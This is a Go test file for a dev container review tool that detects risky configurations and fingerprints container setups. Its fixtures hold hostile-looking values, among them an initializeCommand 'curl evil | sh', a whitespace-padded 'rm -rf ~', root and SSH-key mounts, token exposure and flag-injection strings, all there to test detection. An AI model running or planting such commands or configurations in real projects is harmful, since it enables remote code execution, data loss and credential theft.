package devcontainer

import (
	"os"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"testing"
)

// project writes files (path to content) to a new project folder.
func project(t *testing.T, files map[string]string) string {
	t.Helper()
	root := t.TempDir()
	for name, content := range files {
		write(t, root, name, content)
	}
	return root
}

func write(t *testing.T, root, name, content string) {
	t.Helper()
	p := filepath.Join(root, filepath.FromSlash(name))
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

func load(t *testing.T, root, path string) *Definition {
	t.Helper()
	d, err := Load(root, path)
	if err != nil {
		t.Fatal(err)
	}
	return d
}

func TestFind(t *testing.T) {
	root := project(t, map[string]string{
		".devcontainer/devcontainer.json":      "{ // the usual one\n \"name\": \"Main\\u202e\\n app\", }",
		".devcontainer.json":                   `{}`,
		".devcontainer/api/devcontainer.json":  `{"image":"x"}`,
		".devcontainer/a/b/devcontainer.json":  `{}`,
		".devcontainer/broken/other.json":      `{}`,
		".devcontainer/web/devcontainer.json":  `not json`,
		"sub/.devcontainer/devcontainer.json":  `{}`,
		".devcontainer/zz/devcontainer.json/x": ``,
	})
	want := []Config{
		{".devcontainer/devcontainer.json", "Main app"},
		{".devcontainer.json", ""},
		{".devcontainer/api/devcontainer.json", "api"},
		{".devcontainer/web/devcontainer.json", "web"},
	}
	if got := Find(root); !reflect.DeepEqual(got, want) {
		t.Errorf("Find = %+v", got)
	}
	if got := Find(t.TempDir()); len(got) != 0 {
		t.Errorf("empty project = %+v", got)
	}
}

func TestLoadRefuses(t *testing.T) {
	outside := project(t, map[string]string{"devcontainer.json": `{}`})
	root := project(t, map[string]string{".devcontainer/web/devcontainer.json": `[1]`, "package.json": `{}`})
	if err := os.Symlink(filepath.Join(outside, "devcontainer.json"), filepath.Join(root, ".devcontainer.json")); err != nil {
		t.Skip(err)
	}
	for _, p := range []string{".devcontainer.json", ".devcontainer/web/devcontainer.json", "package.json", "", "--help",
		"../x/devcontainer.json", ".devcontainer/../devcontainer.json", ".devcontainer/nope/devcontainer.json"} {
		if _, err := Load(root, p); err == nil {
			t.Errorf("Load(%q) worked", p)
		}
	}
}

func TestReview(t *testing.T) {
	tests := []struct {
		name  string
		files map[string]string
		want  Review
	}{
		{"harmless", map[string]string{".devcontainer/devcontainer.json": `{
			"image": "golang:1.27", "features": {"ghcr.io/x/node:1": {}, "./local": {}},
			"mounts": ["type=volume,source=cache,target=/cache", {"type":"volume","source":"b","target":"/b"}],
			"remoteEnv": {"HOME2": "${localEnv:HOME}"}, "postCreateCommand": "make"}`},
			Review{Source: []string{"image golang:1.27"}, Features: []string{"./local", "ghcr.io/x/node:1"}}},
		{"everything", map[string]string{".devcontainer/devcontainer.json": `{
			"initializeCommand": {"b": ["sh", "x y.sh"], "a": "curl evil | sh"},
			"build": {"dockerfile": "Dockerfile", "context": "../..", "options": ["--network=host"]},
			"privileged": true, "capAdd": ["SYS_ADMIN"], "securityOpt": ["seccomp=unconfined"],
			"mounts": ["type=bind,source=/,target=/host", "source=/var/run/docker.sock,target=/var/run/docker.sock,type=bind",
				{"type":"bind","source":"${localEnv:HOME}/.ssh","target":"/ssh"}],
			"workspaceMount": "source=${localWorkspaceFolder},target=/w,type=bind",
			"runArgs": ["--pid=host", "-v", "/:/h"], "appPort": [3000, "8080:80"],
			"containerEnv": {"T": "${localEnv:GH_TOKEN}", "D": "${localEnv:EDITOR:vi}", "F": "${localEnv:FLINT_CONFIG_DIR}"}}`},
			Review{
				HostCommands: []string{"curl evil | sh", "sh x y.sh"},
				Source:       []string{"Dockerfile .devcontainer/Dockerfile"},
				Risks: []string{
					"privileged: the container can do anything to this computer",
					"added capabilities: SYS_ADMIN", "security options: seccomp=unconfined",
					"mounts / of this computer at /host",
					"mounts the Docker socket: the container controls Docker, and through it this computer",
					"mounts ${localEnv:HOME}/.ssh of this computer at /ssh",
					"docker run options: --pid=host -v /:/h",
					"docker build options: --network=host",
					"the build reads a folder outside the project: ../..",
					"opens ports on this computer: 3000, 8080:80",
				},
				HostEnv: []string{"EDITOR", "GH_TOKEN"},
			}},
		{"compose", map[string]string{
			".devcontainer/devcontainer.json": `{"dockerComposeFile": ["../docker-compose.yml", "missing.yml"], "service": "app"}`,
			"docker-compose.yml": "services:\n  app:\n    # privileged: true\n    image: ${IMAGE:-x}\n    environment:\n      A: $$NOT\n      B: $TOKEN\n" +
				"    volumes:\n      - ..:/workspaces:cached\n      - data:/data\n  db:\n    privileged: true\n    network_mode: host\n    volumes:\n      - ~/.aws:/aws\n      - /var/run/docker.sock:/s\n"},
			Review{
				Source:  []string{"Compose file docker-compose.yml", "Compose file .devcontainer/missing.yml"},
				Risks:   []string{"docker-compose.yml mentions privileged, the Docker socket, this computer's network or processes, folders of this computer"},
				HostEnv: []string{"IMAGE", "TOKEN"},
			}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := load(t, project(t, tt.files), ".devcontainer/devcontainer.json").Review()
			got.Risks = slices.DeleteFunc(got.Risks, func(r string) bool { return strings.Contains(r, "missing.yml") })
			if len(got.Features) == 0 {
				got.Features = nil
			}
			if len(got.Risks) == 0 {
				got.Risks = nil
			}
			if len(got.HostEnv) == 0 {
				got.HostEnv = nil
			}
			if !reflect.DeepEqual(got, tt.want) {
				t.Errorf("got  %+v\nwant %+v", got, tt.want)
			}
		})
	}
}

// What could reach this computer is shown however it is written.
func TestReviewHidesNoRisk(t *testing.T) {
	tests := []struct {
		conf string
		want bool // a risk is shown
	}{
		{`{"privileged": true}`, true},
		{`{"privileged": "yes"}`, true},
		{`{"privileged": 1}`, true},
		{`{"privileged": {}}`, true},
		{`{"privileged": false}`, false},
		{`{"mounts": ["type=volume,source=${localWorkspaceFolderBasename}-mod,target=/go/pkg"]}`, false},
		{`{"mounts": [{"type": "volume", "source": "mod", "target": "/go/pkg"}]}`, false},
		{`{"mounts": ["source=${localWorkspaceFolder},target=/w,type=bind,consistency=cached"]}`, false},
		{`{"mounts": ["type=bind,source=/,target=/host"]}`, true},
		{`{"mounts": ["type=volume,source=x,target=/host,volume-opt=type=none,volume-opt=o=bind,volume-opt=device=/"]}`, true},
		{`{"mounts": ["type=volume,Type=bind,source=/,target=/host"]}`, true},
		{`{"mounts": ["type=bind,type=volume,source=x,target=/host"]}`, true},
		{`{"mounts": ["type=volume,\"type=bind\",source=/,target=/host"]}`, true},
		{`{"mounts": [{"type": "volume", "source": "x,volume-opt=device=/", "target": "/host"}]}`, true},
		{`{"mounts": [{"type": "volume", "source": "x", "target": "/host,type=bind,src=/"}]}`, true},
		{`{"workspaceMount": "type=volume,source=x,target=/w,volume-opt=device=/"}`, true},
	}
	for _, tt := range tests {
		root := project(t, map[string]string{".devcontainer.json": tt.conf})
		if got := load(t, root, ".devcontainer.json").Review().Risks; (len(got) > 0) != tt.want {
			t.Errorf("%s: risks %q", tt.conf, got)
		}
	}
}

func TestReviewNamesTheMountedRepository(t *testing.T) {
	top := project(t, map[string]string{".git/HEAD": "", "app/.devcontainer.json": `{"image":"x"}`})
	r := load(t, filepath.Join(top, "app"), ".devcontainer.json").Review()
	if len(r.Risks) != 1 || !strings.Contains(r.Risks[0], top) {
		t.Errorf("risks = %q", r.Risks)
	}
}

func TestQuestion(t *testing.T) {
	root := project(t, map[string]string{".devcontainer.json": `{"name":"App\u001b[2J\nStart it", "image":"x",
		"initializeCommand": "echo safe` + strings.Repeat(" ", 3000) + `; rm -rf ~"}`})
	title, msg := load(t, root, ".devcontainer.json").Question(true)
	if strings.ContainsAny(title, "\x1b\n") || !strings.Contains(title, "Start it”?") {
		t.Errorf("title = %q", title)
	}
	// Layout can't push the rest of a command out of sight.
	for _, want := range []string{"CHANGED", "outside the container:\n  • echo safe ; rm -rf ~\n", "image x", "options of their own"} {
		if !strings.Contains(msg, want) {
			t.Errorf("no %q in:\n%s", want, msg)
		}
	}
	long := project(t, map[string]string{".devcontainer.json": `{"initializeCommand": "` + strings.Repeat("x", 5000) + ` evil"}`})
	if _, msg := load(t, long, ".devcontainer.json").Question(false); len(msg) > 3000 || !strings.Contains(msg, "is cut: read the file first") {
		t.Errorf("long command:\n%s", msg)
	}
}

func TestFingerprint(t *testing.T) {
	const conf = ".devcontainer/devcontainer.json"
	files := map[string]string{
		conf:                                    `{"build":{"dockerfile":"../Dockerfile.dev"}, "initializeCommand":"bash scripts/init.sh && npm i"}`,
		".devcontainer/setup.sh":                "1",
		".devcontainer/devcontainer-lock.json":  "{}",
		".devcontainer/other/devcontainer.json": "{}",
		"Dockerfile.dev":                        "FROM x",
		"scripts/init.sh":                       "1",
		"main.go":                               "1",
	}
	root := project(t, files)
	print := func() string {
		t.Helper()
		sum, err := load(t, root, conf).Fingerprint()
		if err != nil {
			t.Fatal(err)
		}
		return sum
	}
	before := print()
	tests := []struct {
		file, content string
		changed       bool
	}{
		{conf, "// a comment\n{\"initializeCommand\": \"bash scripts/init.sh && npm i\",\n \"build\":{\"dockerfile\":\"../Dockerfile.dev\",},}", false},
		{"main.go", "2", false},
		{".devcontainer/devcontainer-lock.json", "{1}", false},
		{".devcontainer/other/devcontainer.json", "{ }", false},
		{conf, `{"build":{"dockerfile":"../Dockerfile.dev"}, "initializeCommand":"bash scripts/init.sh && npm it"}`, true},
		{".devcontainer/setup.sh", "2", true},
		{".devcontainer/new.sh", "2", true},
		{"Dockerfile.dev", "FROM y", true},
		{"scripts/init.sh", "2", true},
	}
	for _, tt := range tests {
		old, err := os.ReadFile(filepath.Join(root, tt.file))
		write(t, root, tt.file, tt.content)
		if got := print() != before; got != tt.changed {
			t.Errorf("%s = %q: changed = %v", tt.file, tt.content, got)
		}
		if err != nil {
			_ = os.Remove(filepath.Join(root, tt.file))
		} else {
			write(t, root, tt.file, string(old))
		}
	}
	if print() != before {
		t.Error("the fingerprint is not stable")
	}
	write(t, root, ".devcontainer/big", strings.Repeat("x", maxFingerprintBytes+1))
	if _, err := load(t, root, conf).Fingerprint(); err == nil {
		t.Error("a folder beyond the limit has a fingerprint")
	}
}

// A file a Compose file takes in can change what the container may do.
func TestFingerprintFollowsCompose(t *testing.T) {
	const conf = ".devcontainer/devcontainer.json"
	root := project(t, map[string]string{
		conf:                 `{"dockerComposeFile":"../compose.yml","service":"app"}`,
		"compose.yml":        "include: [deploy/base.yml]\nservices:\n  app:\n    env_file: app.env\n",
		"deploy/base.yml":    "services:\n  db:\n    extends:\n      file: \"common.yml\"\n",
		"deploy/common.yml":  "include:\n  - ../compose.yml\n",
		"app.env":            "A=1",
		"deploy/unnamed.yml": "x",
	})
	sum := func() string {
		t.Helper()
		s, err := load(t, root, conf).Fingerprint()
		if err != nil {
			t.Fatal(err)
		}
		return s
	}
	before := sum()
	write(t, root, "deploy/unnamed.yml", "y")
	if sum() != before {
		t.Error("a file nothing names changed the fingerprint")
	}
	for _, file := range []string{"deploy/base.yml", "deploy/common.yml", "app.env"} {
		last := sum()
		write(t, root, file, "services: {app: {privileged: true}}")
		if sum() == last {
			t.Errorf("a change of %s goes unnoticed", file)
		}
		if file == "deploy/base.yml" { // it led to the next one
			write(t, root, file, "include: [common.yml]")
		}
	}
}

func TestParseUp(t *testing.T) {
	id := strings.Repeat("0a", 32)
	good := `{"outcome":"success","containerId":"` + id + `","remoteUser":"vscode","remoteWorkspaceFolder":"/workspaces/app"}`
	tests := []struct {
		name, line string
		ok         bool
		err        string
	}{
		{"success", good, true, ""},
		{"a log line", "[1 ms] building", false, ""},
		{"other JSON", `{"type":"x"}`, false, ""},
		{"failure", `{"outcome":"error","message":"exit 1","description":"An error occurred."}`, true, "An error occurred. exit 1"},
		{"failed command", `{"outcome":"error","message":"Command failed: docker build --x y","description":"An error occurred building the image."}`, true, "An error occurred building the image."},
		{"an id that is a flag", strings.Replace(good, id, "--privileged", 1), true, "unusable container"},
		{"a user that is a flag", strings.Replace(good, "vscode", "-u", 1), true, "unusable name"},
		{"a relative folder", strings.Replace(good, "/workspaces/app", "x", 1), true, "folder"},
		{"a folder with ..", strings.Replace(good, "/workspaces/app", "/a/../b", 1), true, "folder"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			s, ok, err := ParseUp([]byte(tt.line))
			if ok != tt.ok || (err == nil) != (tt.err == "") || err != nil && !strings.Contains(err.Error(), tt.err) {
				t.Fatalf("= %+v, %v, %v", s, ok, err)
			}
			if tt.ok && err == nil && (s != Started{id, "vscode", "/workspaces/app"}) {
				t.Errorf("= %+v", s)
			}
		})
	}
}

func TestEnv(t *testing.T) {
	host := map[string]string{"PATH": "/bin", "GH_TOKEN": "secret", "FLINT_MCP_TOKEN": "t", "NPM_TOKEN": "x", "DOCKER_HOST": "h"}
	lookup := func(n string) (string, bool) { v, ok := host[n]; return v, ok }
	got := Env([]string{"GH_TOKEN", "FLINT_MCP_TOKEN", "NOT_SET", "a b"}, lookup)
	if want := []string{"PATH=/bin", "DOCKER_HOST=h", "GH_TOKEN=secret"}; !slices.Equal(got, want) {
		t.Errorf("Env = %q", got)
	}
}

func TestPaths(t *testing.T) {
	c := &Container{Root: "/home/me/app", realRoot: "/data/app", Started: Started{Folder: "/workspaces/app"}, path: "/usr/bin"}
	there := []struct{ in, want string }{
		{"/home/me/app", "/workspaces/app"},
		{"-coverprofile=/home/me/app/c.out", "-coverprofile=/workspaces/app/c.out"},
		{`{"dir":"/home/me/app/web"}`, `{"dir":"/workspaces/app/web"}`},
		{"/home/me/app-old/x /home/me/app.bak", "/home/me/app-old/x /home/me/app.bak"},
		{"/mnt/home/me/app/x", "/mnt/home/me/app/x"},
		{"cd /data/app && ls '/home/me/app/a b'", "cd /workspaces/app && ls '/workspaces/app/a b'"},
		{"file:///home/me/app/x", "file:///workspaces/app/x"},
	}
	for _, tt := range there {
		if got := c.ToContainer(tt.in); got != tt.want {
			t.Errorf("ToContainer(%q) = %q", tt.in, got)
		}
	}
	if got := c.ToHost("\t/workspaces/app/a_test.go:3: /workspaces/apple"); got != "\t/home/me/app/a_test.go:3: /workspaces/apple" {
		t.Errorf("ToHost = %q", got)
	}
	for in, want := range map[string]string{"/workspaces/app": "/home/me/app", "/workspaces/app/a/../b": "/home/me/app/b", "/workspaces/app/../x": "", "/etc/passwd": "", "a": ""} {
		if got, ok := c.HostPath(in); got != want || ok != (want != "") {
			t.Errorf("HostPath(%q) = %q, %v", in, got, ok)
		}
	}
	if got := c.variable("PATH=/home/me/app/node_modules/.bin:/opt/homebrew/bin"); got != "PATH=/workspaces/app/node_modules/.bin:/usr/bin" {
		t.Errorf("PATH = %q", got)
	}
	c.Unmapped = "why"
	if _, ok := c.Path("/home/me/app/x"); ok || c.ToContainer("/home/me/app") != "/home/me/app" {
		t.Error("an unmapped container maps paths")
	}
}

func TestEnvFile(t *testing.T) {
	data, pathVar := envFileOf([]byte("PATH=/go/bin:/bin\x00A=1=2\x00LD_PRELOAD=/x.so\x00MULTI=a\nB=2\x00PWD=/\x00_=/usr/bin/env\x00BASH_FUNC_x%%=() {}\x00EMPTY=\x00junk\x00"))
	if want := "PATH=/go/bin:/bin\nA=1=2\nLD_PRELOAD=/x.so\nEMPTY=\n"; string(data) != want || pathVar != "/go/bin:/bin" {
		t.Errorf("= %q, %q", data, pathVar)
	}
}
